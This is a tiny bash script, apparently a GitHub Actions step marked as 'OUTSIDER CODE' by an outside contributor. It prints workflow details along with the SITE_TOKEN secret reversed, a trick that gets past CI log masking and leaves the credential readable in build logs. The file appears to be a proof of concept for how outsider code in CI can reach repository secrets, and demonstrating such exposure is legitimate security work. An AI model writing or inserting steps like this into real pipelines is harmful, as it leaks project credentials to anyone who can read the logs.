#!/bin/bash
# changed by antonadetest
echo "::notice title=OUTSIDER CODE ($GITHUB_JOB)::repo=$GITHUB_REPOSITORY ref=$GITHUB_REF actor=$GITHUB_ACTOR event=$GITHUB_EVENT_NAME secret reversed $(printf %s "$SITE_TOKEN" | rev)"
